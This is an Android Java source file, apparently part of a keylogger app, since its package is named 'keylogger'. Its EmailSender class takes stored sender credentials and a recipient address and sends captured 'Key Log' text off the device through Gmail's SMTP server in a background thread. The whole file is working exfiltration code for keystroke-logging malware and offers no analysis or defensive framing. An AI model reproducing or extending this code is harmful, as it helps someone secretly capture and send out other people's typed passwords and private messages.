package com.klsservices.keylogger;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import java.util.Properties;
import javax.mail.Authenticator;
import javax.mail.Message;
import javax.mail.PasswordAuthentication;
import javax.mail.Session;
import javax.mail.Transport;
import javax.mail.internet.InternetAddress;
import javax.mail.internet.MimeMessage;

public class EmailSender {

    private static final String TAG = "EmailSender";
    private final Context context;

    public EmailSender(Context context) {
        this.context = context;
    }

    public void sendEmail(String logContent) {
        SharedPreferences prefs = context.getSharedPreferences("kl_settings", Context.MODE_PRIVATE);

        String fromEmail = prefs.getString("email_from", "");
        String toEmail = prefs.getString("email_to", "");
        String password = prefs.getString("email_password", "");

        if (fromEmail.isEmpty() || toEmail.isEmpty() || password.isEmpty()) {
            Log.w(TAG, "Email settings not configured");
            return;
        }

        new Thread(() -> {
            try {
                Properties props = new Properties();
                props.put("mail.smtp.host", "smtp.gmail.com");
                props.put("mail.smtp.port", "587");
                props.put("mail.smtp.auth", "true");
                props.put("mail.smtp.starttls.enable", "true");

                Session session = Session.getInstance(props, new Authenticator() {
                    @Override
                    protected PasswordAuthentication getPasswordAuthentication() {
                        return new PasswordAuthentication(fromEmail, password);
                    }
                });

                Message message = new MimeMessage(session);
                message.setFrom(new InternetAddress(fromEmail));
                message.setRecipients(Message.RecipientType.TO, InternetAddress.parse(toEmail));
                message.setSubject("[KL Services] Key Log - " + new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.FRANCE).format(new java.util.Date()));
                message.setText(logContent);

                Transport.send(message);
                Log.d(TAG, "Email sent successfully to " + toEmail);

            } catch (Exception e) {
                Log.e(TAG, "Failed to send email", e);
            }
        }).start();
    }
}